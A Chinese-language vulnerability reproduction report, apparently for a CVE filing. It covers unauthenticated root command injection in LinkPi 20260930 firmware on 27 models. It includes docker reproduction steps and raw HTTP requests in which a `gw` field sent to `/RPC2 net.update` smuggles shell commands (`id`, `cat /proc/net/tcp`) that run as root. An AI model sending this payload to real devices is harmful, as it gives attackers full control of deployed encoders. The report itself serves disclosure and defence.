# VULN-appsh-onvif-gw-cmd-injection —— LinkPi 20260930 多机型（27/28 机型 PASS，一 ID 一根因）：`/link/shell/app.sh` 未引用 `$gw` 拼入 `sh -c`（`/RPC2 net.update` 写 gw → `mk_onvif_srvd --ifs $eth` → 启动时 root 命令注入）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（27/28，均 PASS）**：c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-appsh-onvif-gw-cmd-injection.py`、`evidence/VULN-appsh-onvif-gw-cmd-injection.pcap` 取自该机型
- **证据**：`evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`（224 帧，sha256 `a9318663b77a674d6215cbbcf20343060c01a867993a27ae8f99d07fb5cacf26`，nonce `RV-543f125f6eff2dca3b1fbefd`）；`poc/VULN-appsh-onvif-gw-cmd-injection.py`
- **估计严重度**：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）
- **未列入机型（1/28）**：ahd01（未取得 PASS 校验，不计入本 ID 的受影响机型声明）

## 受影响机型与逐机型证据（27/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:34:02Z | 222 | GET /config/onv_b4a929dd.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 2 | dec2 | SS626V100 | PASS | 2026-12-20T03:32:59Z | 224 | GET /config/onv_470433f8.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 3 | dp01 | SS524V100 | PASS | 2026-12-20T02:44:17Z | 234 | GET /config/onv_e88d83f5.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 4 | enc1 | HI3520DV400 | PASS | 2026-12-19T16:53:56Z | 186 | GET /config/onv_67daad98.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 5 | enc1pro | SS928V100 | PASS | 2026-12-20T03:16:44Z | 236 | GET /config/onv_59cdbecf.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 6 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:10:44Z | 282 | GET /config/onv_db1ade12.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 7 | enc1v3 | SS524V100 | PASS | 2026-12-20T01:24:10Z | 318 | GET /config/onv_6c2fbcc4.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; gw persisted in /config/netManager.json; source 192.168.65.1 |
| 8 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:07:49Z | 310 | GET /config/onv_e3148929.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 9 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:11:43Z | 222 | GET /config/onv_dc5654cf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 10 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:45Z | 236 | GET /config/onv_80405584.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 11 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:30Z | 224 | GET /config/onv_b893645b.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 12 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:34:56Z | 222 | GET /config/onv_1d75bc77.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 13 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T02:52:16Z | 224 | GET /config/onv_b87b2126.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 14 | enc4s | SS524V100 | PASS | 2026-12-20T02:29:08Z | 222 | GET /config/onv_a38933da.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 15 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:14Z | 238 | GET /config/onv_2d0cd08b.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 16 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:20:49Z | 222 | GET /config/onv_5f13a68c.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 17 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:51Z | 224 | GET /config/onv_0848880f.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 18 | enc8 | SS528V100 | PASS | 2026-12-20T02:54:59Z | 222 | GET /config/onv_59e9cf5d.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 19 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:18:28Z | 298 | GET /config/onv_89120c77.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 20 | encs1 | SS524V100 | PASS | 2026-12-20T02:32:31Z | 346 | GET /config/onv_abe93b9a.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; gw persisted in /config/netManager.json; source 192.168.65.1 |
| 21 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:55Z | 222 | GET /config/onv_690ab8db.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| 22 | encsh | HI3521DV100 | PASS | 2026-12-20T02:03:48Z | 222 | GET /config/onv_658950ce.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 23 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:33Z | 318 | GET /config/onv_c208b132.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 24 | mini | HI3516CV610 | PASS | 2026-12-20T01:35:33Z | 282 | GET /config/onv_45f1ae9a.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 25 | rec1 | SS524V100 | PASS | 2026-12-20T02:44:29Z | 320 | GET /config/onv_efe31ce6.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 26 | uvc2 | SS524V100 | PASS | 2026-12-20T02:40:43Z | 222 | GET /config/onv_d5544405.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 27 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 330 | GET /config/onv_82cef825.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/shell/app.sh` `mk_onvif_srvd()` + `/link/bin/NetManager` RPC（`net.update`）
- 根因：
  - `NetManager` 的 JSON-RPC `net.update` 未鉴权（nginx `/RPC2` 反代 127.0.0.1:6002），接受任意 `gw` 并持久化到 `/link/config/netManager.json`。
  - `app.sh` 的 `mk_onvif_srvd` 把 `gw` 拼入 `onvif_srvd` 的 `--ifs` 参数并经 `sh -c` 执行，未引用 `$gw`。
- 触发：未认证 `POST /RPC2 net.update` 写入含 `; <cmd> ;` 的 `gw`；`app.sh start` 的 `start_monitor()` 在 `onvif_srvd` 未运行时重入 `mk_onvif_srvd`，注入的命令以 root 执行。
- 可观察现象（实测）：
  - `net.update` 返回 `{"result":true}`；`net.getState` 读回注入的 gw；`/config/netManager.json` 持久化。
  - `GET /config/onv_dc5654cf.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 快照显示来自 192.168.65.1 的 ESTABLISHED :80 连接。
- 证据：`evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`（224 帧，sha256 `a9318663b77a674d6215cbbcf20343060c01a867993a27ae8f99d07fb5cacf26`）、`poc/VULN-appsh-onvif-gw-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的运行状态：`NetManager` 在运行（真机 `init.sh` 第 16 行拉起）；`app.sh start` 的 `start_monitor()` 循环在运行（`init.sh` 第 20 行）；`onvif_srvd`/`wsdd` 处于未运行状态（`start_monitor` 只在它们不运行时重入 `mk_onvif_srvd`/`mk_onvif_wsdd`）。
- 真机时序：未认证 `net.update` 写 `gw` → 重启（`init.sh` 起 NetManager → `app.sh start`）→ `mk_onvif_srvd` 用持久化 gw 拼 `sh -c` → root 注入。未认证重启入口 `relay.php system/systemReboot` 可达，但容器无 CAP_SYS_BOOT，未实测重启。
- 本实验容器内：镜像 `entry.sh` 只起 php-fpm/nginx，未走 vendor `init.sh`；用容器内 watcher（docker exec）等待 `net.getState` 的 gw 含 `;` 后按 init.sh 方式执行 `app.sh start`。镜像未改。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 按 init.sh 方式先起 NetManager，再挂一个等待 gw 含 `;` 的 watcher 触发 `app.sh start`（等价于重启后的 init.sh 顺序）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc2v3_20260930 sh -c '. /etc/profile; /qemu-aarch64-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
docker exec -d linkpi_enc2v3_20260930 sh -c '. /etc/profile; i=0; while [ $i -lt 600 ]; do gw=$(/link/shell/util/rpcclient.sh -m net.getState http://127.0.0.1:6002/RPC2 2>/dev/null | jq -r ".gw // empty" 2>/dev/null); case "$gw" in *\;*) break;; esac; usleep 200000; i=$((i+1)); done; . /etc/profile; cd /link/shell; sh /link/shell/app.sh start > /tmp/app.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-appsh-onvif-gw-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-appsh-onvif-gw-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/onv_b893645b.txt` | 404 | 153 |
| 38 | `POST /RPC2` | 200 | 58 |
| 52 | `POST /RPC2` | 200 | 3424 |
| 67 | `POST /RPC2` | 200 | 3424 |
| 80 | `POST /RPC2` | 200 | 3424 |
| 94 | `POST /RPC2` | 200 | 3424 |
| 108 | `POST /RPC2` | 200 | 3424 |
| 123 | `POST /RPC2` | 200 | 3424 |
| 136 | `POST /RPC2` | 200 | 3424 |
| 150 | `POST /RPC2` | 200 | 3424 |
| 164 | `POST /RPC2` | 200 | 3522 |
| 177 | `GET /config/netManager.json` | 200 | 157 |
| 189 | `GET /config/onv_b893645b.txt` | 200 | 39 |
| 201 | `GET /config/onv_src_343392c3.txt` | 200 | 6900 |
| 217 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-543f125f6eff2dca3b1fbefd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=067fa40f68de6f8a4d58cc7280c3193f; path=/
Location: /login.php
```

### 第 2 步：触发：未认证 `POST /RPC2` `net.update`，`gw` 字段里拼 `; id > /link/config/onv_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 236
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-543f125f6eff2dca3b1fbefd
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"eth0 & id > /link/config/onv_b893645b.txt; cat /proc/net/tcp > /link/config/onv_src_343392c3.txt; #\", \"interface\": {\"nmk_e39641\": {\"ip\": \"1.2.3.4\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 3 步：确认：再取 `net.getState`，回显的 `gw` 已被写成注入串

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-543f125f6eff2dca3b1fbefd
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 4 步：读回：`GET /config/onv_<hex>.txt` → `uid=0(root)`

```http
GET /config/onv_b893645b.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-543f125f6eff2dca3b1fbefd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0 groups=0,1001(audio)
```

### 第 5 步：来源：`GET /config/onv_src_<hex>.txt`（注入的 `cat /proc/net/tcp`）

```http
GET /config/onv_src_343392c3.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-543f125f6eff2dca3b1fbefd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  26: 050011AC:0050 0141A8C0:807B 01 00000000:00000000 00:00000000 00000000     0        0 454854290 1 000000008003b0ef 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`：**224 帧**；sha256 `a9318663b77a674d6215cbbcf20343060c01a867993a27ae8f99d07fb5cacf26`
- nonce：`RV-543f125f6eff2dca3b1fbefd`（MANIFEST 同名；PCAP 原始字节出现 **16** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57894`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/onv_b893645b.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /RPC2 net.update accepted unauthenticated: HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": true\n}\n'` |
| PASS | `sync: net.getState() returns the attacker gw (read by rpcclient.sh): gw='eth0 & id > /link/config/onv_b893645b.txt; cat /proc/net/tcp > /link/config/onv_'` |
| PASS | `persist: GET /config/netManager.json contains the attacker gw (survives reboot): HTTP 200 len=157` |
| PASS | `verify: GET /config/onv_b893645b.txt -> uid=0(root) (app.sh mk_onvif_srvd unquoted --ifs $gw): HTTP 200 body='uid=0(root) gid=0 groups=0,1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.5', 80, '192.168.65.1', 32891)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径（容器无法 reboot）。
- `onvif_srvd` 已运行时 `start_monitor` 不重入该分支的行为（真机重启后首个循环满足未运行条件）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-appsh-onvif-gw-cmd-injection.md`
